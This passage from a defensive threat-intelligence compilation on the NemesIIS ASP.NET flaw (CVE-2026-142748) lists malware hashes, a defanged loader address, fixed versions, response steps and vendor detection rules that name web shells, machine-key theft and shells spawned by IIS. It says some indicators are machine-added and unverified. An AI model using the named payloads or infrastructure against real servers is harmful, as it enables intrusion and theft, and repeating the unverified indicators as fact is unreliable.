| `f35d2a1468370ecc8700cca8f11d5dfd5390bed98c7cd4b0b8373f6aef3cfee2` | ELF downloaded to a host | Metasploit Mettle/Meterpreter ELF with C2 on port 8445; host context | [DD] |
| `b20f39fc00d242e706b6c30367ad811c676e0575050a4ec2f30104b696944b49` | `soft.elf` | XMRig Monero miner ELF | [DD] |
| `d5046cdc58e9defb778d7c2eda85fcabf03d50dfd8f9cefb3b1f5b03fe1718ec` | `d1.exe` | Executable whose execution was prevented | [ELH] |
| `d68da6f6700869d5bae41a9df9eb88ae2c6d58fa3ca57f527e7d3ee9e8f83bc8` | `c.exe` | Executable in the Elastic indicator table; role not stated | [ELH] |
| `2f87b0754e7e7dae88e753e29a890d65f0c3edcb6fe688fc97fd8237afb71495` | `d4.exe` | Executable in the Elastic indicator table; role not stated | [ELH] |
| `69c51deecd92d7b1be6436d8fd81c49a6e6a6e4298210cf1dd13331647eb63b1` | `d3.exe` | Executable in the Elastic indicator table; role not stated | [ELH] |
| `359da271d6edf327c626a7048780f8eaa30f4df0564da5d905686b8b4afe4d64` | `d2.exe` | Executable in the Elastic indicator table; role not stated | [ELH] |
| `9f43186ff13c5ff299c1b52b7ba1bfb82f7a48c7cd9620c9d66a58b99a565363` | `s2.exe` | Executable in the Elastic indicator table; role not stated | [ELH] |
| `3203fba3bb9aae8e212b10dd67e6b03f1643ca4b27e6d4d16218a8f741ae0f3a` | `w<8 hex>.aspx` | Web shell written to the web root | [FEC] |
| `4f14d3ba90654680292653715e6ce5995b5f5cc7a66a9c7520b3be39ffe5c918` | `svhost.exe` | Loader downloaded from 91.92.43[.]233:9091 | [NA] |
| `b4e7a8e32430b0b23844318ee88e34e5a7c2faa1cb632852d1fb4556fe3ae5c7` | Not named | Unpacked RAT from the `svhost.exe` loader | [NA] |

Further TDGate artefacts: cache file `.dsync_rs.cache`, markers `__TD_DRIVES__`, `@@TDHOST@@`, `@@TDBOOT@@`, protocol identifier `td-enc-v1`, internal hostnames `td-gate.local` and `td-tun.local` [BP].

Observed follow-on activity across sources: machine key and secret theft, cryptomining (XMRig, MoneroOcean), remote access tools (TDGate, NukeRAT, FleetAgent V8, a Nim-based agent), Cobalt Strike, privilege escalation with GodPotato and a print spooler technique, and attempted Mallox ransomware deployment [H], [FE], [BP], [BD]. Sophos states that the ARTEX agentic offensive framework is being used to exploit the flaw and to orchestrate several attack chains [SO]. Field Effect relays Microsoft guidance that reports ARTEX in many NemesIIS attacks, with commands carrying the framework's name and a number [FE].

## 8. Affected and Fixed Versions

Affected: .NET Framework 3.5 and 4.6.2 to 4.8.1 on Windows Server 2016 to 2025 and a range of Windows 10 and 11 releases. Searchlight also identified Windows Server 2012 and 2012 R2 as vulnerable, and ThreatDefence reports lab confirmation that 2012 R2 is exploitable; Microsoft's guidance lists no update for these. Not affected: ASP.NET Core, .NET 5 and later, Azure App Service on Linux [AW], [FE], [TD].

| Framework line | Fixed build |
|---|---|
| .NET Framework 3.5 | 2.0.50727.8990, 2.0.50727.9077 or 2.0.50727.9192, depending on the Windows release |
| .NET Framework 4.6.2 to 4.7.2 | 4.7.4152.0 |
| .NET Framework 4.8 | 4.8.4813.0 |
| .NET Framework 4.8.1 | 4.8.9366.0 |

Source: [AW], based on Microsoft's CVE record. Verify against the live MSRC advisory before relying on these values.
Update packages per Microsoft's 9 December advisory revision: KB5134786 and KB5137295 (Server 2016), KB5137290 and KB5137289 (Server 2019), KB5137287 and KB5137284 (Server 2022), KB5137282 (Server 2025, Windows 11 24H2 and 25H2), KB5137285 and KB5137288 (Windows 10 21H2 and 22H2), KB5137297 and KB5138063 (Windows 11 26H1), KB5137299 (Windows 11 26H2, fixed 4.8.1 build 4.8.10011.0). Check against the live advisory [TS], [TD], [P].
Huntress also notes a separate http.sys flaw, CVE-2026-145705 (iis2bleed), which leaks machine keys and has its own patch [H]. Symantec relays the researchers' list of Windows updates for it: KB5134635 (Server 2025), KB5133464 (Server 2022) and KB5134640 (Server 2019) [SYM].
Bitdefender and ThreatDefence also point to CVE-2026-105519, a separate IIS-related flaw fixed by a 10 December out-of-band Windows update that Microsoft says is exploited; IIS servers need it in addition to the .NET Framework update [BD], [TD]. Qualys lists the out-of-band packages as KB5143580 (hotpatch KB5143588) for Server 2025, KB5143584 for 2022, KB5143582 for 2019 and KB5143581 for 2016, with a CISA KEV due date of 13 December [Q].
For IIS2Bleed, not for NemesIIS, Symantec relays a log pattern from the researchers: 404 responses to 8.3 short names such as `WEB~1.CON`, followed by 206 responses to the same client. Short-name 404s alone prove nothing [SYM].

## 9. Recommended Use

1. **Patch and restart the whole server.** Worker processes keep vulnerable code loaded until restarted. Verify the `System.Web.dll` ProductVersion under `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\` rather than the installed-updates list [BD].
2. **Hunt from 8 December 2026 onward** on every IIS server that was reachable and unpatched. Start with `w3wp.exe` child processes and the request patterns in section 4, then pivot to files, persistence and network indicators.
3. **Treat confirmed execution as compromise.** Preserve logs, generated assemblies and suspicious files before reboot or clean-up [TS].
4. **Rotate secrets** readable by the application pool identity: ASP.NET machine keys, connection strings, service credentials and cloud keys. Patching does not invalidate stolen machine keys, which permit forged ViewState payloads afterwards [AW], [TS]. The separate HTTP.sys flaw CVE-2026-145705 (IIS2Bleed) can also leak machine keys and needs its own patch; take it into account when judging whether keys may have leaked [H], [SYM].
5. **Check the compatibility switches** in section 5.3; enabled values warrant investigation [TS].
6. **Do not rely on IP blocking.** Use the network indicators for retrospective searches in firewall and proxy logs.

### 9.1 Published detection and mitigation rules

Rules, signatures, queries and controls that vendors have published against this vulnerability. This document names them and points to the source in section 10; it does not reproduce rule content. Take the current version from the source.

| Rule or control | Type | What it covers | Source |
|---|---|---|---|
| Microsoft Azure WAF custom rules named `CVE2026142748` for Azure Front Door, Application Gateway and Application Gateway for Containers | WAF | Request filtering for the exploit path; interim control, not a substitute for patching | [BD], [AW], [TD], [R7] |
| GravityZone Live Search queries | EDR hunt | Finding unpatched IIS servers and sites with legacy path handling | [BD] |
| Huntress detection rules linked from the post | Detection rules | Request, compilation and process stages of the exploit chain | [H] |
| KQL hunting queries for Microsoft Sentinel and Defender for Endpoint, plus a read-only PowerShell triage script | SIEM and EDR hunt | Exploit requests, command execution under IIS, traffic to published addresses, machine key reuse after patching and persistence | [TD] |
| WAF protections for the filename-breakout syntax, with pointers to Microsoft and Corelight guidance | WAF and network detection | Interim control while patching is delayed | [TS] |
| Review of the three compatibility switches listed in section 5.3 | Configuration control | Overrides that re-open the flaw if enabled | [TS] |
| Akamai App and API Protector Adaptive Security Engine Rapid Rule 3000993, IIS/ASP.NET Remote Code Execution Attack Detected (CVE-2026-142748) | WAF | Traversal and Unicode quote patterns in URL paths | [AK] |
| Corelight open-source Zeek and Suricata detections | Network detection | Combinations of exploit request features, including variants without the full stock chain; needs cleartext or decrypted HTTP | [AW], [TS], [P] |
| Qualys VMDR QID 92532 (Microsoft .NET Framework Update for December 2026) | Vulnerability check | Missing December .NET Framework update, via Cloud Agent or authenticated scan | [Q] |
| Previdian virtual patches for Cloudflare, AWS WAF and ModSecurity | WAF | Temporary compensating control until the update is installed | [P] |
| Application configuration review: .NET Framework applications explicitly targeting version 4.6.2 or higher | Configuration control | Disables legacy path handling where compatible; interim measure when patching is delayed | [AK] |
| Huntress NemesIIS Windows 4663 Sigma detection pack | Sigma | `w3wp.exe` reading the WinSxS carrier page; needs file auditing set beforehand; validated with a benign canary | [H] |
| Huntress NemesIIS generated-source and assembly YARA rules (three rules) | YARA | Generated VB source with the breakout, public PoC source and compiled App_Web assemblies; still candidates pending validation | [H] |
| ASP.NET machine-key discovery Sigma rules (process creation and registry access), submitted as SigmaHQ PR #6750 | Sigma | Machine key searches and registry queries beneath `w3wp.exe` | [H] |
| Cloudflare WAF rules (name not given in the source) | WAF | Known exploitation patterns; temporary cover only | [H] |
| Qualys TotalAppSec QID 533834 | Vulnerability check | Web application layer detection of the flaw | [Q] |
| Qualys QID 736624 | Vulnerability check | Further Qualys check for the flaw; product not stated, announced for end of day 9 December | [Q] |
| Qualys TruConfirm validation and InstaScan matching | Vulnerability check | TruConfirm tests exploitability with a non-destructive payload; InstaScan matches the advisory against Cloud Agent inventory of IIS hosts with affected .NET Framework versions | [Q] |
| Symantec SONAR behavioural signatures (two; names in the Symantec Protection Bulletin) | EDR | Suspicious file writes linked to web shells after exploitation | [SYM] |
| Symantec Attack Chain Mitigation signatures (12) for SEP and CBX | EDR | `w3wp.exe` launching shells, PowerShell, script hosts, download tools and scheduled task creation | [SYM] |
| Symantec Data Center Security Windows IIS and Web Server hardening policies | Configuration control | Kernel-level process controls that break the exploitation chain | [SYM] |
| Bitdefender Advanced Threat Control (ATC) | EDR | Behaviour-based blocking of post-exploitation activity; does not stop the request | [BD] |
| Setting `System.IO.UseLegacyPathHandling` to false (VulnCheck suggestion) | Configuration control | Disables legacy path handling; test first, older applications may depend on it | [AW], [VC] |
| Sophos Taegis countermeasures, for example IIS Web Server Spawning Command-Line Interface - Possible Malicious Activity 2; Possible Web Shell on IIS Server; Web Shell Executing PowerShell on IIS; IIS Web Server Runs Whoami | EDR and MDR | `w3wp.exe` child processes, web shell activity and reconnaissance commands; further names listed in the source | [SO] |
| Sophos behavioural detections Access_1b, Access_3b, C2_41d, Exec_30a, Prevent_2a and XDR rule PERSIST-WEBSHELL-W3WP-SUSP-CHILD-1 | EDR | Post-exploitation behaviour and suspicious `w3wp.exe` child processes | [SO] |
| Sophos payload detections, for example Troj/FleetAg-A, Troj/NimAgnt-A, Troj/WebShel-VU, Troj/WebShel-VV, ATK/GPotato-A | Endpoint detection | Payloads seen after exploitation; full list in the source | [SO] |
| Rapid7 InsightIDR and MDR detections: Webshell - Discovery and User Enumeration; Webshell - Commands Launched by Webserver; Webshell - IIS Spawns CMD For Reconnaissance | SIEM and MDR | Web shell style command execution under the IIS worker process | [R7] |
| Rapid7 Intelligence Hub Suricata and Sigma detection rules for CVE-2026-142748 | Network detection and Sigma | Rules for Intelligence Hub customers; names not given in the post | [R7] |
| Rapid7 Exposure Command, Vulnerability Management and Nexpose authenticated checks (8 December 2026 content release) | Vulnerability check | Exposure to the flaw on assessed hosts | [R7] |
| Removal of classic ASP.NET from IIS on servers whose applications do not need it | Configuration control | Removes the vulnerable component where unused; interim measure, not a substitute for patching | [Q] |
| Sophos Firewall (XGS, SFOS) IPS signatures 2313414, 67593 (long-path directory traversal), 67594 (cookieless URL rewrite) and 67595 (filename code injection) | IPS | Exploit request stages at the network edge | [SO] |
| Sophos Endpoint IPS signature 2313414 | Endpoint IPS | Exploit attempts against the .NET Framework flaw on the host | [SO] |
| Elastic ES\|QL rule Potential NemesIIS ASP.NET Remote Code Execution Attempt | SIEM detection | IIS access and error log requests combining VB compiler-directive breakout and multi-dot traversal after decoding; indicates an attempt, not execution | [EL] |
| Symantec WebPulse security categories for observed scanner and payload domains and IPs | URL and IP reputation | Blocking of known infrastructure in WebPulse-enabled products | [SYM] |
| Blackpoint detection and automated containment rules (names not given in the source) | MDR | Exploitation, unauthorised command execution and machine key collection | [BP] |
| ThreatLocker Detect community policies TL.NC.1962 (Known IP for NemesIIS Vulnerability) and TL.AAL.1963 (Potential CVE-2026-142748 Exploitation) | Detection rules | Known exploit infrastructure and exploitation attempts; for investigation, not a patch substitute | [TL] |
| ThreatLocker IIS Ringfencing and PowerShell Ringfencing policies with application control | Application control | Blocks web shell execution and secondary payloads started from the IIS worker process | [TL] |
| Elastic endpoint rules Suspicious Microsoft IIS Worker Descendant; Suspicious Microsoft IIS Child Process; Web Shell Detection: Script Process Child of Common Web Processes; Potential IIS Web Shell File Creation; Potential Shellcode Injection via a WebShell | EDR | Generic IIS post-exploitation behaviour; can miss in-process execution without a child process | [EL] |
| VulnCheck Snort 2.9 and Suricata rules sid 12705019 (Request Path Code Injection Attempt) and sid 12705018 (Canonicalization Bypass, Long Path Variant, Attempt) | IDS | Exploit requests with path code injection and the long-path canonicalization bypass | [VC] |
| Acronis file reputation and URL filtering updates, Acronis EDR and MDR behavioural detection (rule names not given in the source) | Endpoint detection and URL filtering | Payload hashes and attacker URLs from the Acronis threat advisory; follow-on activity under the IIS worker; does not fix the root cause | [AC] |
| Datadog Cloud SIEM rules IIS request path with NemesIIS ASP.NET pre-auth RCE exploitation markers; Azure Front Door request URI with NemesIIS ASP.NET pre-auth RCE exploitation markers; Shell spawned by web server or PHP process; Datadog Workload Protection NemesIIS content pack | SIEM detection and workload protection | Exploit markers in IIS and Azure Front Door logs and shells under the web server; the content pack must be enabled | [DD] |
| Elastic endpoint rules mapped to NemesIIS post-exploitation, for example Whoami Process Activity; Suspicious PowerShell Script with .NET Reflection; Payload Decoded via CertUtil; Potential Shellcode Injection via CLR; Windows Defender Exclusions via WMI; Suspicious Windows Server Update Service Child Process | EDR | Discovery, runtime machine key reflection, web shell delivery, in-process shellcode and WMI persistence; full list in the source | [ELH] |
| Elastic hunting queries (osquery, YARA, ES\|QL, KQL) for generated App_Web assemblies, dropped web shells, IIS application tampering, machine key targeting and ViewState validation failures after key rotation | Hunting queries | Compilation artefacts and machine key abuse, including after rotation | [ELH] |
| Enhanced IIS logging of the `X-C`, `X-Cmd` and `X-NT` request headers and the `X-Marker` response header | Configuration control | Makes header-driven command execution visible in IIS logs | [FEC] |
| N-able critical-severity custom detection and hunt query (names not given), Anomalous PowerShell Activity detection, NemesIIS network sensor signatures | EDR and network detection | Exploit requests and PowerShell activity under the IIS worker | [NA] |

## 10. Sources

| Key | Source | URL |
|---|---|---|
| [H] | Huntress, "Exploitation of NemesIIS (CVE-2026-142748) Targets IIS Servers Running ASP.NET" | https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet |
| [AW] | Arctic Wolf, "NemesIIS (CVE-2026-142748), Unauthenticated Remote Code Execution in ASP.NET on .NET Framework, Exploited Within Hours of Disclosure" | https://arcticwolf.com/resources/blog/nemesiis-cve-2026-142748-unauthenticated-remote-code-execution-in-asp-net-on-net-framework-exploited/ |
| [FE] | Field Effect, "Mass exploitation of NemesIIS (CVE-2026-142748) against IIS servers" | https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748 |
| [BP] | Blackpoint Cyber, "NemesIIS: Exploitation Attempts and ASP.NET Machine Key Targeting" | https://blackpointcyber.com/blog/nemesiis-exploitation-attempts-and-asp-net-machine-key-target/ |
| [BD] | Bitdefender, "Technical Advisory: NemesIIS Pre-Authentication RCE in IIS and ASP.NET Framework (CVE-2026-142748)" and IOC file | https://www.bitdefender.com/en-us/blog/businessinsights/technical-advisory-nemesiis-rce-in-iis-and-aspnet-framework-cve-2026-142748 and https://github.com/bitdefender/malware-ioc/blob/master/2026_12-nemesiis-iocs.csv |
| [TS] | TrustedSec, "NemesIIS: CVE-2026-142748, Detection, and Response" | https://trustedsec.com/blog/nemesiis-detection-and-response |
| [Q] | Qualys, "NemesIIS (CVE-2026-142748): Find and Fix Exploited ASP.NET Servers Now" | https://blog.qualys.com/vulnerabilities-threat-research/2026/12/09/nemesiis-cve-2026-142748-find-and-fix-exploited-asp-net-servers-now |
| [P] | Previdian, "NemesIIS (CVE-2026-142748): What We Know So Far" | https://blog.previdian.com/nemesiis-cve-2026-142748-what-we-know-so-far/ |
| [TD] | ThreatDefence, "NemesIIS CVE-2026-142748: IIS RCE Patching and Hunting" | https://threatdefence.com/article/nemesiis-cve-2026-142748-iis-aspnet-rce-patching-hunting |
| [SYM] | Symantec, "NemesIIS and IIS2Bleed: Critical Microsoft IIS Flaws Put Web Servers at Risk" | https://www.security.com/threat-intelligence/nemesiis-iis2bleed-iis-vulnerabilities |
| [AK] | Akamai Security Research, "CVE-2026-142748: Unauthenticated RCE (NemesIIS)" | https://www.akamai.com/blog/security-research/cve-2026-142748-unauthenticated-rce-nemesiis |
| [SO] | Sophos, "NemesIIS exploitation targets ASP.NET machine keys" | https://sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys |
| [R7] | Rapid7, "NemesIIS (CVE-2026-142748): Critical Unauthenticated Remote Code Execution in Microsoft .NET Framework" | https://rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework |
| [EL] | Elastic Security Labs, detection rules for NemesIIS and iis2bleed | https://www.elastic.co/security-labs/threat-command/nemesiis-iis2bleed-detection |
| [TL] | ThreatLocker, threat intelligence on NemesIIS and how to protect yourself | https://www.threatlocker.com/blog/threatlocker-threat-intelligence-on-nemesiis-zero-day-proof-of-concept-and-how-to-protect-yourself |
| [VC] | VulnCheck, blog post on CVE-2026-142748 (NemesIIS) with detection rules and workaround | https://www.vulncheck.com/blog/cve-2026-142748-nemesiis |
| [AC] | Acronis, "Critical NemesIIS vulnerability in IIS and ASP.NET: what you need to know" | https://www.acronis.com/en/blog/posts/critical-nemesiis-vulnerability-in-iis-and-aspnet-what-you-need-to-know/ |
| [ACT] | Acronis Threat Research Unit, "NemesIIS, 48 hours in: who is exploiting CVE-2026-142748, and what they want" | https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/ |
| [DD] | Datadog Security Labs, NemesIIS exploitation and detection | https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/ |
| [ELH] | Elastic Security Labs, "Beyond the exploit: Hunting NemesIIS post-exploitation in the wild" | https://www.elastic.co/security-labs/threat-command/nemesiis-post-exploitation-hunting-iis |
| [FEC] | Field Effect, analysis of how the NemesIIS campaign evolved | https://fieldeffect.com/blog/nemesiis-how-the-campaign-evolved |
| [NA] | N-able, NemesIIS: what we are seeing in the wild and what we did about it | https://n-able.com/blog/nemesiis-what-were-seeing-in-the-wild-what-we-did-and-are-doing-about-it |

Referenced but not reviewed directly for this document: the Searchlight Cyber write-up (https://www.slcyber.io/research/nemesiis-writeup) and a repository of lab-observed indicators (https://github.com/soufianetahiri/iis2bleed-nemesiis-iocs).

## 11. Limitations

- The Bitdefender IOC file has 49 lines; the hosts and file names in sections 5.2 and 6.1 and the Mallox and `nvm.exe` SHA-256 values in section 7 were taken from it, MD5 values are not listed here. Pull the complete file directly from the repository.
- The ThreatDefence page is now fetched by the automated check and confirms several addresses and a loader hash; the addresses in the second list of section 6.3 were originally taken from a search excerpt of its hunting query and are also listed by Rapid7, but their first reporter is still not established.
- Vendor posts are being updated several times a day. Sources written on 8 and 9 December that state "no indicators" or "not exploited" are superseded.
- Sophos is now fetched directly [SO]; its expanded indicator list on GitHub has not been reviewed for this document.
- The `c2py` implant and the hosts of the NemesIIS-End campaign rest on Symantec alone; no second source confirmed them when they were added.
- Event IDs are given by few sources: Huntress describes Security event 4663 for `w3wp.exe` reading the WinSxS carrier (only with auditing set beforehand) and Sysmon events 1, 11 and 23 for the compilation stage; ThreatDefence uses event 4688 in example queries. Other sources give none.
- The file names of the three Huntress SHA-256 values for the MSBuild ransomware chain in section 7 were assigned from a flattened table on the Huntress page; check them against the post. MD5 and SHA-1 values are not listed here.
- Updates after the initial version are produced by an automated task. Hashes, IP addresses and defanged host names that it adds are checked literally against the fetched page of a cited source before publication; file names, commands and context are not machine-verified. Verify indicators against the original sources before acting on them.

## 12. Change Log

Newest entry first. Times in UTC.

| Date and time | Change |
|---|---|
| 2026-12-15 05:43 | Added FE loader hashes [FE], DD and ELH hashes, hosts and host artefacts [DD], [ELH], compiler sequence [ACT]; new sources Field Effect campaign evolution and N-able with hashes, hosts, persistence, markers and rules [FEC], [NA]; confirmed rows with [FEC], [NA] |
| 2026-12-15 05:40 | Added Huntress MSBuild ransomware chain, C2 and three hashes [H]; FE header-driven variants, markers, exploit sources and loader hashes [FE]; new sources Acronis TRU, Datadog and Elastic hunting with hosts, hashes, persistence and rules [ACT], [DD], [ELH]; timeline [SO] |
| 2026-12-12 03:25 | Added Acronis timeline entry: corrected first observed activity at 09:22 UTC on 9 December and continued attacker commands on compromised servers on 11 December [AC] |
| 2026-12-12 02:24 | Added Acronis as a source and a rules row for its file reputation and URL filtering coverage, EDR and MDR detection and hardening guidance [AC] |
| 2026-12-12 01:25 | Added Huntress update 7 victim count [H]; Bitdefender file: four payload hosts and domains, two SHA-256 values, file paths, svc32 and system32 backdoor accounts, RDP-3389 rule name and output markers [BD] |
| 2026-12-12 00:25 | Added TdAgent nw2.exe and loader SHA-256 values, two payload hosts, a shared Cloudflare IP, nwt.exe paths, WinNetCacheSvc persistence and ransomware extensions [AW]; confirmed two hosts with [AW] |
| 2026-12-11 23:56 | Added AD discovery commands, sh.aspx and ARTEX note [FE], FleetAgent persistence path [BP], SQL Server stager ports [BD], iis2bleed KBs [SYM]; restored ThreatLocker rules [TL], Elastic endpoint rules [EL]; new source VulnCheck with Snort/Suricata SIDs [VC] |
| 2026-12-11 23:24 | Added Active Directory discovery command line and ~~D~~ to ~~END~~ output section labels from Field Effect update 9 [FE] |
| 2026-12-11 21:24 | Added Sophos Weaxor ransomware telemetry (22 servers, 21 organisations from 9 December) to the timeline [SO] |
| 2026-12-11 18:24 | Added ThreatLocker detect policies TL.NC.1962 and TL.AAL.1963 and ringfencing controls to the rules table; new source [TL] |
| 2026-12-11 18:14 | Added default_jsbg.ashx web shell, hash, headers, decimal-IP download, Notepad++ sideloading and npp tasks [FE]; beacon URIs [BD], [R7]; timeline [TD], [H]; Rapid7 IP correction; CVE-2026-105519 KBs [Q]; Sophos IPS, Elastic, Symantec, Blackpoint rules; new source [EL] |
| 2026-12-11 11:55 | Added timeline entries [AW], [BD], [SO], [P]; three Rapid7-listed addresses, conhost.exe payload and pwd check [R7], [SO], [FE]; Rapid7 and Qualys controls; confirmed rows with [R7], [SO], [SYM]; updated limitations on 6.3 and Sophos |
| 2026-12-11 06:24 | Added Rapid7 Intelligence Hub Suricata and Sigma rules to the rules table and confirmed the Azure WAF rules and the Cobalt Strike stager address with [R7] |
| 2026-12-11 05:24 | Added Sophos [SO] and Rapid7 [R7] as sources: Taegis, Sophos and InsightIDR detections, new output markers and file pattern; confirmed loader hash and Cobalt Strike host with [R7] |
| 2026-12-11 04:24 | Added Qualys TruConfirm exploitability validation and InstaScan inventory matching to the rules table [Q] |
| 2026-12-11 03:01 | Deep review: added Huntress counts, TD scale figures, request, process, file and persistence patterns, CVE-2026-105519 note, Sigma, YARA, Qualys, Symantec, Bitdefender and config rules; corrected WAF rule name and event ID limitation [H], [AW], [FE], [BD], [SYM], [TD], [Q] |
| 2026-12-11 00:25 | Added four stager and download hosts and the file.exe shellcode loader SHA-256 from the Bitdefender IOC file [BD] |
| 2026-12-10 22:24 | Added Huntress update 6 victim count, CISA ransomware flag and Microsoft exploited status, plus Bitdefender winhost.exe path and MARKEROK and ARTEX-P5- markers [H], [TD], [BD] |
| 2026-12-10 20:25 | Confirmed script download host 45.86.68[.]64 with a further source [BP] |
| 2026-12-10 18:24 | Added Akamai configuration control (target framework 4.6.2 or higher) to the rules table [AK] |
| 2026-12-10 17:50 | Added Huntress update 5 counts, FE exploit sources and chunked upload, SYM stager hosts, hashes and host artefacts, BD nvm.exe hash and stager ports, TD loader hash, P source addresses, KB list, and rules from Akamai, Corelight, Qualys, Previdian [H], [FE], [SYM], [BD], [TD], [P], [BP], [Q], [AK] |
| 2026-12-10 17:39 | Added section 9.1 with published detection and mitigation rules [BD], [H], [TD], [TS]; documented the automated source check |
| 2026-12-10 16:59 | Added Symantec indicators for the NemesIIS-End and NemesIIS-VBS activity (c2py implant, loaders, hosts, three hashes, scanning sources) and the Mallox SHA-256 from the Bitdefender file; attributions checked against the sources [SYM], [BD], [FE], [H] |
| 2026-12-10 16:41 | Added Huntress update 4 indicators (14 hashes, hosting addresses, files, persistence, victim count) and further Bitdefender hosts and file names; confirmed existing hosts [H], [BD] |
| 2026-12-10 16:22 | Document renamed to a stable file name, licence added, change log introduced |
| 2026-12-10 16:00 | Initial version |
